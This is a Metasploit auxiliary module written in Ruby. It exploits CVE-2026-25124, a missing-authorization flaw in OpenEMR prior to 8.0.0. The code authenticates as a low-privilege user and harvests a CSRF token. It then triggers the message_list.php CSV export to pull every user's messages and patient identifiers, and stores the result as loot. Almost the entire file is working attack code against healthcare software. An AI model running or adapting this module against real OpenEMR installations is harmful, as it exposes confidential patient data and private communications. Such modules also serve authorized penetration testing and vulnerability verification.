##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Message List Report Export Missing Authorization',
        'Description' => %q{
          Authorization bypass / information disclosure (CWE-862) in OpenEMR prior to 8.0.0.
          interface/reports/message_list.php runs its message-list queries (all users'
          messages and patient identifiers) with no permission check; only a CSRF token
          gates it. A low-privilege user can export the full message list via
          form_csvexport=true, disclosing other users' messages and patient data.
        },
        'Author' => [
          'AMENDER / Rezwanul Haque',
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25124']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate as', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'Password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default'])
      ]
    )
  end

  # Merge a Set-Cookie string from a response into our running cookie jar,
  # keeping the newest value for each cookie name. Returns a "k=v; k2=v2" string.
  def merge_cookies(jar, new_cookies)
    return jar if new_cookies.to_s.empty?

    new_cookies.to_s.split(/;\s*/).each do |pair|
      next unless pair.include?('=')

      name, value = pair.split('=', 2)
      name = name.to_s.strip
      next if name.empty?
      # Skip cookie attributes, not actual cookies.
      next if %w[path domain expires max-age secure httponly samesite].include?(name.downcase)

      jar[name] = value.to_s.strip
    end
    jar
  end

  def cookie_string(jar)
    jar.map { |k, v| "#{k}=#{v}" }.join('; ')
  end

  # Try to extract a CSRF token value from an HTML/JS body using several
  # patterns, since OpenEMR exposes the token both as a hidden form field
  # (csrf_token_form) and as a JavaScript variable (csrf_token_js).
  def extract_csrf(body)
    return nil if body.to_s.empty?

    patterns = [
      # hidden input, name before value
      /name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/i,
      # hidden input, value before name
      /value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/i,
      # JS variable: csrf_token_js = "..."  /  'csrf_token' : '...'
      /csrf_token[a-z_]*["']?\s*[:=]\s*["']([0-9a-f]{16,})["']/i,
      # any csrf-ish token assignment near a long hex value
      /csrf[^"']{0,40}["']([0-9a-f]{32,})["']/i
    ]

    patterns.each do |re|
      return Regexp.last_match(1) if body =~ re
    end

    nil
  end

  # Fetch a fresh CSRF token from one of several candidate source pages that
  # OpenEMR renders for an authenticated session. The report endpoint itself
  # carries the token, but it may not render its form without extra params, so
  # several fallbacks are tried.
  def fetch_csrf_token(cookies)
    sources = [
      ['interface', 'reports', 'message_list.php'],
      ['interface', 'main', 'finder', 'dynamic_finder.php'],
      ['interface', 'main', 'tabs', 'main.php'],
      ['interface', 'main', 'main_screen.php']
    ]

    sources.each do |parts|
      res = send_request_cgi(
        'method' => 'GET',
        'uri' => normalize_uri(target_uri.path, *parts),
        'cookie' => cookies,
        'vars_get' => { 'site' => datastore['SITE'] }
      )
      next unless res && res.body

      tok = extract_csrf(res.body)
      return tok if tok && !tok.empty?
    end

    nil
  end

  def run
    site = datastore['SITE']
    jar = {}

    # Phase 0: seed the PHP session by GETting the login screen.
    # Not every deployment sets a cookie here; don't hard-fail if it doesn't,
    # the authenticated session cookie is established by the login POST below.
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login_screen.php'),
      'vars_get' => { 'site' => site }
    )
    unless res
      print_error('No response from target while seeding session (login_screen.php).')
      return
    end
    merge_cookies(jar, res.get_cookies)

    # Phase 1: POST credentials to main_screen.php.
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie_string(jar),
      'vars_get' => {
        'auth' => 'login',
        'site' => site
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => site,
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from target during login.')
      return
    end
    merge_cookies(jar, res.get_cookies)

    if jar.empty?
      print_error('Failed to obtain a PHP session cookie.')
      return
    end

    location = res.headers['Location'].to_s
    if location =~ /login_screen\.php/i || res.body.to_s =~ /login_screen\.php|error=1/i
      print_error('Authentication failed (redirected back to login screen).')
      return
    end

    # Phase 2 (two-phase login): finalize the session by following the
    # main.php?token_main=... redirect when present. The session may not be
    # authenticated until this URL is fetched.
    if location =~ /token_main/
      fin = send_request_cgi(
        'method' => 'GET',
        'uri' => normalize_uri(target_uri.path, location.sub(%r{^https?://[^/]+}, '').sub(%r{^.*?/interface/}, 'interface/')),
        'cookie' => cookie_string(jar),
        'vars_get' => { 'site' => site }
      )
      merge_cookies(jar, fin.get_cookies) if fin
    end

    # Also load the main tabs page once; OpenEMR finalizes some session state
    # (and renders the CSRF token) only after the authenticated UI is loaded.
    fin2 = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'tabs', 'main.php'),
      'cookie' => cookie_string(jar),
      'vars_get' => { 'site' => site }
    )
    merge_cookies(jar, fin2.get_cookies) if fin2

    print_status("Authenticated as '#{datastore['USERNAME']}'; session finalized.")

    # Fetch the CSRF token that gates the report endpoint.
    csrf = fetch_csrf_token(cookie_string(jar))
    if csrf.nil? || csrf.empty?
      print_error('Could not obtain csrf_token_form; endpoint is CSRF-gated.')
      return
    end
    print_status("Obtained csrf_token_form: #{csrf}")

    # Phase 3: trigger the missing-authorization CSV export.
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'reports', 'message_list.php'),
      'cookie' => cookie_string(jar),
      'vars_get' => { 'site' => site },
      'vars_post' => {
        'csrf_token_form' => csrf,
        'form_refresh' => 'true',
        'form_csvexport' => 'true',
        'form_from_date' => '2000-01-01',
        'form_to_date' => '2100-12-31'
      }
    )
    unless res
      print_error('No response from message_list.php export request.')
      return
    end

    body = res.body.to_s

    fail_markers = ['login_screen.php', 'not authorized', 'Access denied', 'csrfNotVerified']
    if body =~ /Site ID is missing/i
      print_error('Request failed: Site ID is missing from session data.')
      return
    end
    if body =~ /session.?timeout/i
      print_error('Request failed: session timeout page returned.')
      return
    end
    fail_markers.each do |fm|
      if body.include?(fm)
        print_error("Request blocked / unauthorized (marker: #{fm}).")
        return
      end
    end

    marker = 'AMNDRLEAKx7'
    unless body.include?(marker)
      print_error("Confirmation marker '#{marker}' not found in export; target not vulnerable or no disclosed data.")
      return
    end

    print_good('Vulnerable: missing authorization on message_list.php CSV export (CVE-2026-25124).')
    print_good("Disclosed message list contained confirmation marker '#{marker}'.")

    loot_path = store_loot(
      'openemr.message_list.csv',
      'text/csv',
      datastore['RHOST'],
      body,
      'message_list_export.csv',
      'OpenEMR CVE-2026-25124 message list CSV export'
    )
    print_good("Export saved to: #{loot_path}")
  end
end
